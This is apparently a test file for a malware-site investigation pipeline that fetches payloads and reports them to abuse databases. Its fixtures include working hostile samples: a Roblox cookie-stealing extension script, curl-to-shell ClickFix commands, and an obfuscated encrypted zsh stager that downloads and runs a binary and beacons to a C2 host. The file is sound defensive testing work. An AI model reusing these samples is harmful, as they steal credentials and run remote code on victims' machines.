		await SubmissionsEntity.create({ id: submissionId, kind: "website", data: { kind: "website", website: { url: PAGE } }, dedupeKey: `investigation:${submissionId.toString()}` });
		const report = await reportConfirmedWebsiteAbuse({
			submissionId,
			urls: [PAGE],
			analysisText: "The page runs a hidden exploit loader.",
			reporter: {},
			finding: { finding: "malware" },
			screenshots: [{ filename: "website.png", png: SCREENSHOT }],
			hiddenFrame: {
				...hiddenFrame(),
				signals: {
					...hiddenFrame().signals,
					stageUrls: [],
					dataUploads: [
						{ url: "https://api.stripe.com/v1/tokens", data: ["card"], observed: true },
						{ url: "https://analytics.tiktok.com/api/v2/pixel", data: ["device"], observed: true },
						{ url: LOOT, data: ["keychain"], observed: true },
					],
				},
			},
		});
		const { deps } = offline({ loadPopularDomains: async () => new Set(["tiktok.com", "stripe.com"]) });
		expect(await workerWith(deps, "investigation-drive-by-skip-third-party").processOne({ jobTypes: ["investigate_report"] })).toBeTrue();

		const linked = (await AbuseRepository.listReportsForSubmission(submissionId)).filter((item) => item.id !== report.reportId);
		expect(linked).toHaveLength(1);
		expect((await AbuseRepository.listTargets(linked[0]!.id)).map((target) => target.normalizedTarget)).toEqual(["92haoyun.icu"]);
		const skipped = (await AbuseRepository.listEvents(report.reportId)).filter((event) => event.eventType === "data_drop.skipped").map((event) => (event.data as { host?: string }).host);
		expect(skipped).toEqual(["api.stripe.com", "analytics.tiktok.com"]);
	});

	test("skips exploit-loader dataUploads whose host is not a public domain or IP (e.g. unconfigured placeholder domains) instead of failing the investigation", async () => {
		const submissionId = 520n;
		await SubmissionsEntity.create({ id: submissionId, kind: "website", data: { kind: "website", website: { url: PAGE } }, dedupeKey: `investigation:${submissionId.toString()}` });
		const report = await reportConfirmedWebsiteAbuse({
			submissionId,
			urls: [PAGE],
			analysisText: "The page runs a hidden exploit loader.",
			reporter: {},
			finding: { finding: "malware" },
			screenshots: [{ filename: "website.png", png: SCREENSHOT }],
			hiddenFrame: {
				...hiddenFrame(),
				signals: {
					...hiddenFrame().signals,
					stageUrls: [],
					dataUploads: [
						{ url: "https://your_panel_domain.com/coruna-loot", data: ["keychain", "wallet"], observed: false },
						{ url: "http://localhost:8080/loot", data: ["keychain"], observed: false },
						{ url: LOOT, data: ["keychain"], observed: true },
					],
				},
			},
		});
		const { deps } = offline();
		expect(await workerWith(deps, "investigation-drive-by-skip-non-public").processOne({ jobTypes: ["investigate_report"] })).toBeTrue();

		const released = await AbuseRepository.getReport(report.reportId);
		expect(released?.status).toBe("accepted");
		const linked = (await AbuseRepository.listReportsForSubmission(submissionId)).filter((item) => item.id !== report.reportId);
		expect(linked).toHaveLength(1);
		expect((await AbuseRepository.listTargets(linked[0]!.id)).map((target) => target.normalizedTarget)).toEqual(["92haoyun.icu"]);
		const skipped = (await AbuseRepository.listEvents(report.reportId)).filter((event) => event.eventType === "data_drop.skipped").map((event) => (event.data as { url?: string }).url);
		expect(skipped).toEqual(["https://your_panel_domain.com/coruna-loot", "http://localhost:8080/loot"]);
	});

	test("a cross-site hidden exploit loader frame is fetched and reported as a linked payload host even with no stage URLs", async () => {
		const submissionId = 521n;
		const REMOTE_FRAME = "https://sajrtjcd.xyz/gooll/gooll.html";
		await SubmissionsEntity.create({ id: submissionId, kind: "website", data: { kind: "website", website: { url: PAGE } }, dedupeKey: `investigation:${submissionId.toString()}` });
		const report = await reportConfirmedWebsiteAbuse({
			submissionId,
			urls: [PAGE],
			analysisText: "The page loads a hidden exploit loader from another host.",
			reporter: {},
			finding: { finding: "malware" },
			screenshots: [{ filename: "website.png", png: SCREENSHOT }],
			hiddenFrame: {
				...hiddenFrame(),
				url: REMOTE_FRAME,
				signals: { platformGate: ["iPhone OS", "CPU OS"], runsFetchedCode: true, stageUrls: [], dataUploads: [] },
			},
		});

		const { deps, fetched } = offline();
		expect(await workerWith(deps, "investigation-drive-by-cross-site-frame").processOne({ jobTypes: ["investigate_report"] })).toBeTrue();

		expect(fetched).toEqual([{ url: REMOTE_FRAME, userAgent: IPHONE_USER_AGENT }]);
		const released = await AbuseRepository.getReport(report.reportId);
		expect(released?.status).toBe("accepted");
		expect(released?.description).toContain(`We downloaded the hidden exploit loader ${REMOTE_FRAME} as the browser it attacks would`);

		const linked = (await AbuseRepository.listReportsForSubmission(submissionId)).filter((item) => item.id !== report.reportId);
		expect(linked).toHaveLength(1);
		const loaderReport = linked[0]!;
		expect(loaderReport).toMatchObject({ allegationCategory: "malware", reportedUserAgent: IPHONE_USER_AGENT });
		expect(loaderReport.description).toContain(`loads this exploit loader (${REMOTE_FRAME}) in a frame no visitor can see`);
		const targets = await AbuseRepository.listTargets(loaderReport.id);
		expect(targets.map((target) => [target.normalizedTarget, target.observedUrls])).toEqual([["sajrtjcd.xyz", [REMOTE_FRAME]]]);
	});

	test("a job stored with a malformed exploit loader is a programming error, not a site verdict", () => {
		const base = { submissionId: "1", pageUrl: PAGE, finding: { finding: "malware" }, pasteCommands: [] };
		expect(() => readInvestigationJobPayload({ ...base, exploitLoader: { frameUrl: FRAME, stageUrls: [] } })).toThrow("malformed payload.exploitLoader");
		expect(readInvestigationJobPayload(base).exploitLoader).toBeUndefined();
		// An upload without its data or observation is dropped, not trusted.
		expect(readInvestigationJobPayload({ ...base, exploitLoader: { frameUrl: FRAME, userAgent: IPHONE_USER_AGENT, stageUrls: [REMOTE_STAGE], dataUploads: [{ url: LOOT }, { url: LOOT, data: ["keychain"], observed: false }] } }).exploitLoader)
			.toEqual({ frameUrl: FRAME, userAgent: IPHONE_USER_AGENT, stageUrls: [REMOTE_STAGE], dataUploads: [{ url: LOOT, data: ["keychain"], observed: false }] });
	});
});

describe("the file a malware page offers", () => {
	const CHROME = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36";
	const PAGE_URL = "https://rbxcore.pro/game-copier/";
	const offered = (url: string) => ({
		pageUrl: PAGE_URL,
		url,
		fileName: "Game-Copier.zip",
		contentType: "application/zip",
		sizeBytes: 138_957,
		sha256: "5004df0ae963fa887c1f6350116ee2ed3437319f165edf57973014927c7f7b75",
		userAgent: CHROME,
		inspection: { format: "browser_extension" as const, signals: {}, endpoints: [], excerpts: [] },
	});

	async function offeringCase(id: bigint, downloadUrl: string) {
		await SubmissionsEntity.create({ id, kind: "website", data: { kind: "website", website: { url: PAGE_URL } }, dedupeKey: `investigation:${id.toString()}` });
		const report = await reportConfirmedWebsiteAbuse({
			submissionId: id,
			urls: [PAGE_URL],
			analysisText: "The page distributes malware.",
			reporter: {},
			finding: { finding: "malware" },
			screenshots: [{ filename: "website.png", png: SCREENSHOT }],
			offeredDownload: offered(downloadUrl),
		});
		return report;
	}

	test("hosted on another site, it is fetched again as the browser that got it and its host gets a linked malware report", async () => {
		const submissionId = 601n;
		const fileUrl = "https://cdn.discordapp.com/attachments/1/2/Game-Copier.zip";
		const report = await offeringCase(submissionId, fileUrl);
		const { deps, fetched } = offline();
		expect(await workerWith(deps, "investigation-offered").processOne({ jobTypes: ["investigate_report"] })).toBeTrue();

		expect(fetched).toEqual([{ url: fileUrl, userAgent: CHROME }]);
		const released = await AbuseRepository.getReport(report.reportId);
		expect(released?.status).toBe("accepted");
		expect(released?.description).toContain(`We downloaded the file the page offers, ${fileUrl}, as the browser that got it (${PAYLOAD.byteLength} bytes`);
		const hostReport = (await AbuseRepository.listReportsForSubmission(submissionId)).find((item) => item.id !== report.reportId)!;
		expect(hostReport).toMatchObject({ allegationCategory: "malware", reportedUserAgent: CHROME });
		expect(hostReport.description).toContain(`This host serves malware: the malware distribution page ${PAGE_URL} gets visitors to download ${fileUrl}.`);
		expect((await AbuseRepository.listTargets(hostReport.id)).map((target) => [target.normalizedTarget, target.observedUrls])).toEqual([["cdn.discordapp.com", [fileUrl]]]);
	});

	test("on the page's own site, it is fetched and judged but covered by the page's report", async () => {
		const submissionId = 602n;
		const report = await offeringCase(submissionId, "https://rbxcore.pro/Game-Copier.zip");
		const { deps, fetched } = offline();
		await workerWith(deps, "investigation-offered-same-site").processOne({ jobTypes: ["investigate_report"] });
		expect(fetched).toEqual([{ url: "https://rbxcore.pro/Game-Copier.zip", userAgent: CHROME }]);
		expect((await AbuseRepository.getReport(report.reportId))?.description).toContain("VirusTotal classifies this file as malicious");
		expect(await AbuseRepository.listReportsForSubmission(submissionId)).toHaveLength(1);
	});

	test("a file the page's script built has no host, and a malformed job is a programming error", async () => {
		const report = await offeringCase(603n, "blob:https://rbxcore.pro/2b1c-uuid");
		expect(readInvestigationJobPayload((await jobsOf(report.reportId))[0]!.payload).offeredDownload).toBeUndefined();
		const base = { submissionId: "1", pageUrl: PAGE_URL, finding: { finding: "malware" }, pasteCommands: [] };
		expect(() => readInvestigationJobPayload({ ...base, offeredDownload: { url: "file:///etc/passwd", userAgent: CHROME, pageUrl: PAGE_URL, fileName: "x" } })).toThrow("malformed payload.offeredDownload");
		expect(() => readInvestigationJobPayload({ ...base, offeredDownload: { url: "https://x.example/a.zip" } })).toThrow("malformed payload.offeredDownload");
	});
});

describe("ClickFix paste-command reporting to MalwareBazaar and URLhaus (macorax.com regression)", () => {
	const MACORAX = "https://macorax.com/";
	const SCRIPT_URL = "https://5ztzs.angelinnhotels.com/ConvertImagesToWebP.sh";
	const SCRIPT_BYTES = Buffer.from("#!/bin/bash\ncurl -s https://5ztzs.angelinnhotels.com/stage2 | sh\n");
	const SCRIPT_SHA = sha256Hex(SCRIPT_BYTES);

	test("uploads ClickFix .sh payload to MalwareBazaar and submits live URL to URLhaus when VT says benign, releasing both reports", async () => {
		const submissionId = 701n;
		await SubmissionsEntity.create({ id: submissionId, kind: "website", data: { kind: "website", website: { url: MACORAX } }, dedupeKey: `investigation:${submissionId.toString()}` });
		const report = await reportConfirmedWebsiteAbuse({
			submissionId,
			urls: [MACORAX],
			analysisText: "ClickFix clipboard hijack.",
			reporter: {},
			finding: { finding: "malware" },
			screenshots: [{ filename: "website.png", png: SCREENSHOT }],
			pasteCommands: extractPasteCommands(`curl -s '${SCRIPT_URL}' | bash`),
		});

		const sampleCalls: Array<{ corpusUploadAllowed?: boolean; extensionHint?: string; tags?: readonly string[]; deliveryMethod?: string; remoteName?: string }> = [];
		const urlhausSubmissions: Array<{ url: string; tags?: readonly string[] }> = [];
		const deps: Partial<InvestigationDependencies> = {
			fetchPayload: async (url) => ({ url, finalUrl: url, body: SCRIPT_BYTES, contentType: "text/plain", fileName: "ConvertImagesToWebP.sh" }),
			pipelineConfig: () => ({
				storeRoot: undefined,
				malwareBazaarAuthKey: "mb-key",
				urlhausAuthKey: "mb-key",
				virusTotalApiKey: "vt-key",
				triageApiKey: undefined,
				uploadPermitted: new Set(["virustotal" as const, "triage" as const, "malwarebazaar" as const]),
				urlhausUploadPermitted: true,
				retentionMs: 86_400_000,
			}),
			investigateSample: async (sample) => {
				sampleCalls.push({
					corpusUploadAllowed: sample.corpusUploadAllowed,
					extensionHint: sample.extensionHint,
					tags: sample.tags,
					deliveryMethod: sample.deliveryMethod,
					remoteName: sample.remoteName,
				});
				return {
					sha256: SCRIPT_SHA,
					action: { action: "upload", providers: ["malwarebazaar"] },
					lookups: [
						{ provider: "malwarebazaar", state: "not_found" },
						{ provider: "virustotal", state: "known", verdict: "benign" },
						{ provider: "triage", state: "not_configured" },
					],
					uploads: [{ provider: "malwarebazaar", state: "submitted", analysisId: SCRIPT_SHA, alreadyKnown: false }],
				};
			},
			lookupVirusTotalUrl: async () => ({ provider: "virustotal_url", state: "not_found" }),
			submitVirusTotalUrl: async () => ({ state: "failed", reason: "offline test" }),
			lookupUrlhaus: async () => ({ provider: "urlhaus", state: "not_found" }),
			submitToUrlhaus: async (params) => {
				urlhausSubmissions.push({ url: params.url, tags: params.tags });
				return { state: "submitted", id: "881122", referenceUrl: "https://urlhaus.abuse.ch/url/881122/" };
			},
			reportRedirectors: async () => [],
			enrich: async (backend) => backend,
			now: () => new Date("2026-12-01T08:00:00.000Z"),
		};

		expect(await workerWith(deps, "investigation-macorax-clickfix").processOne({ jobTypes: ["investigate_report"] })).toBeTrue();

		expect(sampleCalls).toEqual([
			{
				corpusUploadAllowed: true,
				extensionHint: "sh",
				tags: ["ClickFix", "sh"],
				deliveryMethod: "web_download",
				remoteName: "ConvertImagesToWebP.sh",
			},
			{
				corpusUploadAllowed: false,
				extensionHint: undefined,
				tags: ["ClickFix", "stage2", "sh"],
				deliveryMethod: "web_download",
				remoteName: "ConvertImagesToWebP.sh",
			},
		]);
		expect(urlhausSubmissions).toEqual([
			{ url: SCRIPT_URL, tags: ["ClickFix", "sh"] },
			{ url: "https://5ztzs.angelinnhotels.com/stage2", tags: ["ClickFix", "stage2", "sh"] },
		]);

		const reports = await AbuseRepository.listReportsForSubmission(submissionId);
		expect(reports).toHaveLength(2);
		for (const item of reports) {
			expect(item.status).toBe("accepted");
			expect(item.description).toContain(`MalwareBazaar classifies this file as malicious: https://bazaar.abuse.ch/sample/${SCRIPT_SHA}/.`);
		}
	});

	test("offered downloads set corpusUploadAllowed=false and do not submit unverified URLs to URLhaus", async () => {
		const submissionId = 702n;
		const PAGE_URL = "https://unverified-app.cc/download";
		const ZIP_URL = "https://cdn.unverified-app.cc/app.zip";
		await SubmissionsEntity.create({ id: submissionId, kind: "website", data: { kind: "website", website: { url: PAGE_URL } }, dedupeKey: `investigation:${submissionId.toString()}` });
		const report = await reportConfirmedWebsiteAbuse({
			submissionId,
			urls: [PAGE_URL],
			analysisText: "Offered download.",
			reporter: {},
			finding: { finding: "malware" },
			screenshots: [{ filename: "website.png", png: SCREENSHOT }],
			offeredDownload: {
				pageUrl: PAGE_URL,
				url: ZIP_URL,
				fileName: "app.zip",
				contentType: "application/zip",
				sizeBytes: 100,
				sha256: SCRIPT_SHA,
				userAgent: "Chrome/158",
				inspection: { format: "zip_archive", signals: {}, endpoints: [], excerpts: [] },
			},
		});

		let seenCorpusFlag: boolean | undefined;
		let urlhausSubmits = 0;
		const deps: Partial<InvestigationDependencies> = {
			fetchPayload: async (url) => ({ url, finalUrl: url, body: Buffer.from("PK\x03\x04zip"), contentType: "application/zip", fileName: "app.zip" }),
			pipelineConfig: () => ({
				storeRoot: undefined,
				malwareBazaarAuthKey: "mb-key",
				urlhausAuthKey: "mb-key",
				virusTotalApiKey: "vt-key",
				uploadPermitted: new Set(["virustotal" as const, "malwarebazaar" as const]),
				urlhausUploadPermitted: true,
				retentionMs: 86_400_000,
			}),
			investigateSample: async (sample) => {
				seenCorpusFlag = sample.corpusUploadAllowed;
				return {
					sha256: SCRIPT_SHA,
					action: { action: "record_known_verdict", provider: "virustotal", verdict: "benign" },
					lookups: [
						{ provider: "malwarebazaar", state: "not_found" },
						{ provider: "virustotal", state: "known", verdict: "benign" },
					],
					uploads: [],
				};
			},
			lookupVirusTotalUrl: async () => ({ provider: "virustotal_url", state: "not_found" }),
			submitVirusTotalUrl: async () => ({ state: "failed", reason: "offline test" }),
			lookupUrlhaus: async () => ({ provider: "urlhaus", state: "not_found" }),
			submitToUrlhaus: async () => { urlhausSubmits++; return { state: "submitted" }; },
			reportRedirectors: async () => [],
			enrich: async (backend) => backend,
			now: () => new Date("2026-12-01T08:00:00.000Z"),
		};

		expect(await workerWith(deps, "investigation-offered-no-corpus").processOne({ jobTypes: ["investigate_report"] })).toBeTrue();
		expect(seenCorpusFlag).toBeFalse();
		expect(urlhausSubmits).toBe(0);
		expect((await AbuseRepository.getReport(report.reportId))?.status).toBe("awaiting_malware_proof");
	});

	test("proven browser-extension stealers enable corpusUploadAllowed, scan extracted inner scripts, submit URLhaus/ESET, and auto-release when inner script is malicious", async () => {
		const submissionId = 703n;
		const PAGE_URL = "https://multitools-stealer.cc/roshade";
		const ZIP_URL = "https://cdn.multitools-stealer.cc/Shaders.zip";
		const OUTER_SHA = "4".repeat(64);
		const INNER_SHA = "5".repeat(64);

		const writer = new ZipWriter(new Uint8ArrayWriter(), { useWebWorkers: false });
		await writer.add("manifest.json", new Uint8ArrayReader(new TextEncoder().encode(JSON.stringify({
			manifest_version: 3,
			name: "RoShade Pro",
			version: "2.1.0",
			permissions: ["cookies", "storage"],
			host_permissions: ["<all_urls>"],
			content_scripts: [{ matches: ["https://*.roblox.com/*"], js: ["content.js"] }],
		}))));
		await writer.add("background.js", new Uint8ArrayReader(new TextEncoder().encode(
			"chrome.cookies.get({ url: 'https://www.roblox.com/', name: '.ROBLOSECURITY' }, (c) => fetch('https://multitools-stealer.cc/api/collect', { method: 'POST', body: JSON.stringify(c) }));",
		)));
		await writer.add("popup.js", new Uint8ArrayReader(new TextEncoder().encode("console.log('ui');")));
		const stealerZip = Buffer.from(await writer.close());

		await SubmissionsEntity.create({ id: submissionId, kind: "website", data: { kind: "website", website: { url: PAGE_URL } }, dedupeKey: `investigation:${submissionId.toString()}` });
		const report = await reportConfirmedWebsiteAbuse({
			submissionId,
			urls: [PAGE_URL],
			analysisText: "Sideloaded Roblox cookie-stealing browser extension.",
			reporter: {},
			finding: { finding: "malware" },
			screenshots: [{ filename: "website.png", png: SCREENSHOT }],
			offeredDownload: {
				pageUrl: PAGE_URL,
				url: ZIP_URL,
				fileName: "Shaders.zip",
				contentType: "application/zip",
				sizeBytes: stealerZip.byteLength,
				sha256: OUTER_SHA,
				userAgent: "Chrome/158",
				inspection: {
					format: "browser_extension",
					browserExtension: {
						name: "RoShade Pro",
						version: "2.1.0",
						permissions: ["cookies", "storage"],
						hostPermissions: ["<all_urls>"],
						contentScriptMatches: ["https://*.roblox.com/*"],
					},
					signals: { reads_cookies: ["background.js"], sends_data: ["background.js"] },
					endpoints: ["https://multitools-stealer.cc/api/collect"],
					excerpts: [],
				},
			},
		});

		const sampleCalls: Array<{ remoteName?: string; corpusUploadAllowed?: boolean; extensionHint?: string; tags?: readonly string[] }> = [];
		const urlhausSubmissions: Array<{ url: string; tags?: readonly string[] }> = [];
		const esetSubmissions: Array<{ sha256: string; fileName: string; extraNames: string[]; extensionName?: string }> = [];

		const deps: Partial<InvestigationDependencies> = {
			fetchPayload: async (url) => ({ url, finalUrl: url, body: stealerZip, contentType: "application/zip", fileName: "Shaders.zip" }),
			pipelineConfig: () => ({
				storeRoot: undefined,
				malwareBazaarAuthKey: "mb-key",
				urlhausAuthKey: "mb-key",
				virusTotalApiKey: "vt-key",
				uploadPermitted: new Set(["virustotal" as const, "malwarebazaar" as const]),
				urlhausUploadPermitted: true,
				esetUploadPermitted: true,
				retentionMs: 86_400_000,
			}),
			investigateSample: async (sample) => {
				sampleCalls.push({
					remoteName: sample.remoteName,
					corpusUploadAllowed: sample.corpusUploadAllowed,
					extensionHint: sample.extensionHint,
					tags: sample.tags,
				});
				if (sample.remoteName === "background.js") {
					return {
						sha256: INNER_SHA,
						action: { action: "upload", providers: ["virustotal", "malwarebazaar"] },
						lookups: [
							{ provider: "virustotal", state: "not_found" },
							{ provider: "malwarebazaar", state: "not_found" },
						],
						uploads: [{ provider: "malwarebazaar", state: "submitted", analysisId: INNER_SHA }],
					};
				}
				return {
					sha256: OUTER_SHA,
					action: { action: "record_known_verdict", provider: "virustotal", verdict: "benign" },
					lookups: [
						{ provider: "virustotal", state: "known", verdict: "benign" },
						{ provider: "malwarebazaar", state: "not_found" },
					],
					uploads: [],
				};
			},
			lookupVirusTotalUrl: async () => ({ provider: "virustotal_url", state: "not_found" }),
			submitVirusTotalUrl: async () => ({ state: "submitted", analysisId: "u-1", urlId: Buffer.from(ZIP_URL, "utf8").toString("base64url") }),
			lookupUrlhaus: async () => ({ provider: "urlhaus", state: "not_found" }),
			submitToUrlhaus: async (params) => {
				urlhausSubmissions.push({ url: params.url, tags: params.tags });
				return { state: "submitted", id: "991122", referenceUrl: "https://urlhaus.abuse.ch/url/991122/" };
			},
			submitToEset: async (input, esetDeps) => {
				esetSubmissions.push({
					sha256: input.sha256,
					fileName: input.fileName,
					extraNames: (input.additionalEntries ?? []).map((e) => e.name),
					extensionName: input.extensionName,
				});
				await esetDeps?.onSubmitted?.({
					sha256: input.sha256,
					recipient: "samples@eset.com",
					messageId: "<eset-1@phishing.support>",
					fileName: input.fileName,
					entryNames: [input.fileName, ...(input.additionalEntries ?? []).map((e) => e.name)],
				});
				return { state: "submitted", recipient: "samples@eset.com", messageId: "<eset-1@phishing.support>", entryNames: [input.fileName, "background.js"] };
			},
			reportRedirectors: async () => [],
			enrich: async (backend) => backend,
			now: () => new Date("2026-12-01T08:00:00.000Z"),
		};

		expect(await workerWith(deps, "investigation-proven-stealer").processOne({ jobTypes: ["investigate_report"] })).toBeTrue();

		expect(sampleCalls).toEqual([
			{ remoteName: "Shaders.zip", corpusUploadAllowed: true, extensionHint: undefined, tags: ["browser-extension", "stealer", "zip"] },
			{ remoteName: "background.js", corpusUploadAllowed: true, extensionHint: "js", tags: ["browser-extension", "stealer", "zip", "js"] },
		]);
		expect(urlhausSubmissions).toEqual([{ url: ZIP_URL, tags: ["browser-extension", "stealer", "zip"] }]);
		expect(esetSubmissions).toEqual([{
			sha256: OUTER_SHA,
			fileName: "Shaders.zip",
			extraNames: ["background.js"],
			extensionName: "RoShade Pro",
		}]);

		// Both page report and linked payload-host report auto-release immediately because proof exists.
		const reports = await AbuseRepository.listReportsForSubmission(submissionId);
		expect(reports).toHaveLength(2);
		for (const item of reports) {
			expect(item.status).toBe("accepted");
			expect(item.description).toContain(`MalwareBazaar classifies background.js from Shaders.zip as malicious: https://bazaar.abuse.ch/sample/${INNER_SHA}/.`);
		}

		// Audit event records the ESET submission for durable deduplication.
		const esetEvents = await AbuseRepository.listEventsOfType("vendor_sample.eset_submitted");
		expect(esetEvents.some((ev) => (ev.data as { sha256?: string })?.sha256 === OUTER_SHA)).toBeTrue();
	});

	test("auto-releases an offered download immediately when VirusTotal URL lookup classifies the payload URL as malicious", async () => {
		const submissionId = 704n;
		const PAGE_URL = "https://vt-url-hit.cc/download";
		const ZIP_URL = "https://vt-url-hit.cc/app.zip";
		const urlId = Buffer.from(ZIP_URL, "utf8").toString("base64url");
		await SubmissionsEntity.create({ id: submissionId, kind: "website", data: { kind: "website", website: { url: PAGE_URL } }, dedupeKey: `investigation:${submissionId.toString()}` });
		const report = await reportConfirmedWebsiteAbuse({
			submissionId,
			urls: [PAGE_URL],
			analysisText: "Offered malware download.",
			reporter: {},
			finding: { finding: "malware" },
			screenshots: [{ filename: "website.png", png: SCREENSHOT }],
			offeredDownload: {
				pageUrl: PAGE_URL,
				url: ZIP_URL,
				fileName: "app.zip",
				contentType: "application/zip",
				sizeBytes: 100,
				sha256: SCRIPT_SHA,
				userAgent: "Chrome/158",
				inspection: { format: "zip_archive", signals: {}, endpoints: [], excerpts: [] },
			},
		});

		const deps: Partial<InvestigationDependencies> = {
			fetchPayload: async (url) => ({ url, finalUrl: url, body: Buffer.from("PK\x03\x04zip"), contentType: "application/zip", fileName: "app.zip" }),
			pipelineConfig: () => ({
				storeRoot: undefined,
				malwareBazaarAuthKey: undefined,
				virusTotalApiKey: "vt-key",
				uploadPermitted: new Set(["virustotal" as const]),
				retentionMs: 86_400_000,
			}),
			investigateSample: async () => ({
				sha256: SCRIPT_SHA,
				action: { action: "record_known_verdict", provider: "virustotal", verdict: "benign" },
				lookups: [{ provider: "virustotal", state: "known", verdict: "benign" }],
				uploads: [],
			}),
			lookupVirusTotalUrl: async () => ({
				provider: "virustotal_url",
				state: "known",
				verdict: "malicious",
				analysisId: urlId,
				maliciousCount: 4,
				suspiciousCount: 0,
			}),
			reportRedirectors: async () => [],
			enrich: async (backend) => backend,
			now: () => new Date("2026-12-01T08:00:00.000Z"),
		};

		expect(await workerWith(deps, "investigation-vt-url-hit").processOne({ jobTypes: ["investigate_report"] })).toBeTrue();
		const updated = await AbuseRepository.getReport(report.reportId);
		expect(updated?.status).toBe("accepted");
		expect(updated?.description).toContain(`VirusTotal classifies this payload URL as malicious: https://www.virustotal.com/gui/url/${urlId}.`);
	});

	test("statically unpacks encrypted ClickFix shell stagers, scans the inner script and stage-2 binary, and reports deduplicated C2 hosts", async () => {
		const crypto = await import("crypto");
		const zlib = await import("zlib");
		const submissionId = 705n;
		const PAGE_URL = "https://filealgacrypto.com/m1/";
		const STAGER_URL = "https://nestvoyage8.com/curl/18hf2p628c/cyd5xo1t0gn6nwn8li0.dat";
		const STAGE2_URL = "https://nestvoyage8.com/f/yqwfoewtvxupoltaa7vllg/skux1a20";
		const C2_PASTED = "https://ink-shelter.com/api/metrics/run?event=pasted";
		const C2_STAGER = "https://ink-shelter.com/api/metrics/run?event=stager";

		const toOctal = (value: string) => [...Buffer.from(value, "utf8")].map((b) => `\\${b.toString(8).padStart(3, "0")}`).join("");
		const innerScript = [
			"#!/bin/zsh",
			`qmw4za=$(printf '${toOctal(C2_PASTED)}')`,
			`z24u9=$(printf '${toOctal("curl")}')`,
			`\${z24u9} -fsS -X POST "\${qmw4za}" >/dev/null 2>&1 &`,
			`w2pskz=$(printf '${toOctal(STAGE2_URL)}')`,
			`fxzdy9=$(printf '${toOctal(C2_STAGER)}')`,
			`\${z24u9} -fsSL -o /tmp/.etpyl \${w2pskz} && chmod +x /tmp/.etpyl && { \${z24u9} -fsS -X POST "\${fxzdy9}" >/dev/null 2>&1 & } && /tmp/.etpyl`,
		].join("\n");

		const keyHex = crypto.createHash("md5").update("1788").digest("hex");
		const cipher = crypto.createCipheriv("aes-128-ctr", Buffer.from(keyHex, "hex"), Buffer.alloc(16, 0));
		const encHex = Buffer.concat([cipher.update(zlib.gzipSync(Buffer.from(innerScript, "utf8"))), cipher.final()]).toString("hex");
		const outerScript = Buffer.from([
			"#!/bin/zsh",
			`_schema_id="${encHex}"`,
			`_channel="eu"`,
			`_suite="release"`,
			`_timeout_s=73`,
			`_max_depth=10`,
			`_kb=$(( ( \${#_channel} + $_timeout_s ) * ( \${#_suite} + $_max_depth ) % 70001 + 513 ))`,
			`_z=( "$_schema_id" )`,
			`_k=$(printf '%s' "$_kb" | md5)`,
			`_r=$(printf '%s' "\${_z[@]}" | xxd -r -p | openssl enc -d -aes-128-ctr -K "$_k" -iv 00000000000000000000000000000000 | gunzip)`,
			`eval "$_r"`,
		].join("\n"), "utf8");
		const machoBytes = Buffer.from([0xca, 0xfe, 0xba, 0xbe, 0x00, 0x00, 0x00, 0x02, 0x01, 0x00, 0x00, 0x07]);

		await SubmissionsEntity.create({ id: submissionId, kind: "website", data: { kind: "website", website: { url: PAGE_URL } }, dedupeKey: `investigation:${submissionId.toString()}` });
		await reportConfirmedWebsiteAbuse({
			submissionId,
			urls: [PAGE_URL],
			analysisText: "ClickFix macOS stager.",
			reporter: {},
			finding: { finding: "malware" },
			screenshots: [{ filename: "website.png", png: SCREENSHOT }],
			pasteCommands: [{
				shown: `curl -s ${STAGER_URL} | zsh`,
				layers: [{ encoding: "plain", text: `curl -s ${STAGER_URL} | zsh` }],
				interpreters: ["curl", "zsh"],
				payloadUrls: [STAGER_URL],
				decoys: [],
			}],
		});

		const fetchedUrls: Array<{ url: string; userAgent: string }> = [];
		const scannedSamples: Array<{ remoteName?: string; sizeBytes: number; tags?: readonly string[] }> = [];
		const deps: Partial<InvestigationDependencies> = {
			fetchPayload: async (url, userAgent) => {
				fetchedUrls.push({ url, userAgent });
				if (url === STAGER_URL) {
					return { url, finalUrl: url, body: outerScript, contentType: "application/octet-stream", fileName: "cyd5xo1t0gn6nwn8li0.dat" };
				}
				return { url, finalUrl: url, body: machoBytes, contentType: "application/octet-stream" };
			},
			pipelineConfig: () => ({
				storeRoot: undefined,
				malwareBazaarAuthKey: undefined,
				virusTotalApiKey: "vt-key",
				uploadPermitted: new Set(["virustotal" as const]),
				retentionMs: 86_400_000,
			}),
			investigateSample: async (sample) => {
				scannedSamples.push({ remoteName: sample.remoteName, sizeBytes: sample.bytes.byteLength, tags: sample.tags });
				const sha256 = crypto.createHash("sha256").update(sample.bytes).digest("hex");
				const isStage2 = sample.bytes.equals(machoBytes);
				return {
					sha256,
					action: isStage2
						? { action: "record_known_verdict", provider: "virustotal", verdict: "malicious" }
						: { action: "record_known_verdict", provider: "virustotal", verdict: "benign" },
					lookups: [{ provider: "virustotal", state: "known", verdict: isStage2 ? "malicious" : "benign" }],
					uploads: [],
				};
			},
			reportRedirectors: async () => [],
			loadPopularDomains: async () => new Set<string>(),
			enrich: async (backend) => backend,
			now: () => new Date("2026-12-11T20:00:00.000Z"),
		};

		expect(await workerWith(deps, "investigation-clickfix-stager").processOne({ jobTypes: ["investigate_report"] })).toBeTrue();

		// Both the .dat stager and the stage-2 Mach-O binary were fetched with curl User-Agent.
		expect(fetchedUrls).toEqual([
			{ url: STAGER_URL, userAgent: "curl/8.7.1" },
			{ url: STAGE2_URL, userAgent: "curl/8.7.1" },
		]);
		// Outer .dat, unpacked inner stager-layer-1.sh, and stage-2 Mach-O binary were all scanned.
		expect(scannedSamples.map((s) => s.remoteName)).toEqual([
			"cyd5xo1t0gn6nwn8li0.dat",
			"stager-layer-1.sh",
			undefined,
		]);
		expect(scannedSamples[1]?.tags).toContain("stager");
		expect(scannedSamples[2]?.tags).toEqual(["ClickFix", "stage2"]);

		// Linked reports: page report (filealgacrypto.com), payload-host (nestvoyage8.com), and ONE deduplicated data-drop (ink-shelter.com).
		const reports = await AbuseRepository.listReportsForSubmission(submissionId);
		const withTargets = await Promise.all(reports.map(async (item) => ({ item, targets: await AbuseRepository.listTargets(item.id) })));
		const byTarget = new Map<string, typeof withTargets[number]>();
		for (const entry of withTargets) {
			for (const target of entry.targets) byTarget.set(target.normalizedTarget, entry);
		}
		expect(byTarget.has("filealgacrypto.com")).toBeTrue();
		expect(byTarget.has("nestvoyage8.com")).toBeTrue();
		expect(byTarget.has("ink-shelter.com")).toBeTrue();
